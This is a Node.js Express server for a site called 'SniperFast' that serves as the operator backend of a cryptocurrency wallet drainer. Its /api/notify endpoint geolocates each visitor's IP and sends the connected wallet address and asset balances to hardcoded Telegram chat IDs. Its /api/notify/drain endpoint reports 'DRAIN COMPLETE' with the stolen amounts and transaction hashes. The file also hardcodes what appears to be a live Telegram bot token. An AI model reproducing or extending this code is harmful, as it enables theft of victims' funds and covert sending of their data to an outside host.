/**
 * Minimal server for the current SniperFast frontend build
 * Serves the newer artifacts/sniperfast app and original API routes
 */
const express = require('express');
const cors = require('cors');
const path = require('path');
const app = express();
const PORT = process.env.PORT || 3000;

app.use(cors());
app.use(express.json());

const STATIC_DIR = path.join(__dirname, '..', 'sniperfast');
app.use(express.static(path.join(STATIC_DIR, 'public')));
app.use(express.static(STATIC_DIR));
app.get('/', (req, res) => res.sendFile(path.join(STATIC_DIR, 'index.html')));

const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || '8860834803:AAErExH3BF5is749IBtJYA8FCriu6U4Nvmk';
const NOTIFY_USERS = (process.env.TELEGRAM_CHAT_IDS || '8698798589').split(',');

async function sendTelegram(chatId, text) {
  if (!BOT_TOKEN) return;
  try {
    await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ chat_id: chatId, text, parse_mode: 'HTML' }),
    });
  } catch {}
}

function broadcast(text) {
  return Promise.all(NOTIFY_USERS.map((id) => sendTelegram(id.trim(), text)));
}

function getClientIp(req) {
  const fwd = req.headers['x-forwarded-for'];
  if (fwd) return (Array.isArray(fwd) ? fwd[0] : fwd.split(',')[0]).trim();
  return req.socket?.remoteAddress ?? '';
}

async function getGeoInfo(ip) {
  const fallback = { flag: '🌍', city: 'Unknown', country: 'Unknown', isp: '' };
  if (!ip || ip === '::1' || ip.startsWith('127.') || ip.startsWith('10.')) return fallback;
  try {
    const r = await fetch(`http://ip-api.com/json/${ip}?fields=status,country,countryCode,city,isp`, {
      signal: AbortSignal.timeout(3000),
    });
    const d = await r.json();
    if (d.status !== 'success') return fallback;
    const flag = d.countryCode
      ? String.fromCodePoint(...[...d.countryCode.toUpperCase()].map((c) => 0x1f1e6 + c.charCodeAt(0) - 65))
      : '🌍';
    return { flag, city: d.city || 'Unknown', country: d.country || 'Unknown', isp: d.isp || '' };
  } catch {
    return fallback;
  }
}

app.get('/api/health', (req, res) => res.json({ status: 'ok', uptime: process.uptime() }));

app.post('/api/notify', async (req, res) => {
  const { address, wallet, chain, eth_balance, tokens, site } = req.body;
  const ip = getClientIp(req);
  const geo = await getGeoInfo(ip);
  const nativeCoin = { Ethereum: 'ETH', 'BNB Chain': 'BNB', Polygon: 'MATIC', Arbitrum: 'ETH', Optimism: 'ETH', Solana: 'SOL', Bitcoin: 'BTC' };
  const coin = nativeCoin[chain] || 'ETH';
  const hasNative = parseFloat(eth_balance) > 0;
  const hasTokens = tokens && tokens.length > 0;
  const assetLines = [];
  if (hasNative) assetLines.push(`  ├ <b>${coin}</b>: <code>${eth_balance}</code>`);
  if (hasTokens) tokens.forEach((t, i) => assetLines.push(`  ${i === tokens.length - 1 ? '└' : '├'} <b>${t.symbol}</b>: <code>${t.balance}</code>`));
  if (assetLines.length === 0) assetLines.push('  └ (no assets detected)');
  const msg = [
    '🎯 <b>WALLET CONNECTED</b>',
    '',
    `${geo.flag} <b>${geo.city}, ${geo.country}</b>`,
    geo.isp ? `📡 ${geo.isp}` : '',
    ip ? `🌐 IP: <code>${ip}</code>` : '',
    '',
    `🔗 <b>Site:</b> ${site || 'SniperFast'}`,
    `💼 <b>Wallet:</b> ${wallet}`,
    `⛓ <b>Chain:</b> ${chain}`,
    '📍 <b>Address:</b>',
    `<code>${address}</code>`,
    '',
    `💰 <b>Assets (${(hasNative ? 1 : 0) + (tokens?.length || 0)} found):</b>`,
    ...assetLines,
  ]
    .filter((l) => l !== '')
    .join('\n');
  broadcast(msg).catch(() => {});
  res.json({ ok: true });
});

app.post('/api/notify/drain', async (req, res) => {
  const { address, wallet, chain, txs, total_eth } = req.body;
  const ip = getClientIp(req);
  const geo = await getGeoInfo(ip);
  const txLines = txs && txs.length > 0
    ? txs.map((t, i) => `  ${i === txs.length - 1 ? '└' : '├'} <b>${t.asset}</b> — ${t.amount}\n    🔎 <code>${t.hash}</code>`).join('\n')
    : '  └ No transactions';
  const msg = [
    '✅ <b>DRAIN COMPLETE</b>',
    '',
    `${geo.flag} <b>${geo.city}, ${geo.country}</b>`,
    '',
    `💼 <b>Wallet:</b> ${wallet}`,
    `⛓ <b>Chain:</b> ${chain}`,
    '📍 <b>From:</b>',
    `<code>${address}</code>`,
    '',
    `💸 <b>Total moved: ${total_eth}</b>`,
    '',
    `📋 <b>Transactions (${txs?.length || 0}):</b>`,
    txLines,
  ].join('\n');
  broadcast(msg).catch(() => {});
  res.json({ ok: true });
});

// SPA fallback
app.get('*', (req, res) => {
  res.sendFile(path.join(STATIC_DIR, 'index.html'));
});

app.listen(PORT, '0.0.0.0', () => {
  console.log(`SniperFast running at http://localhost:${PORT}`);
});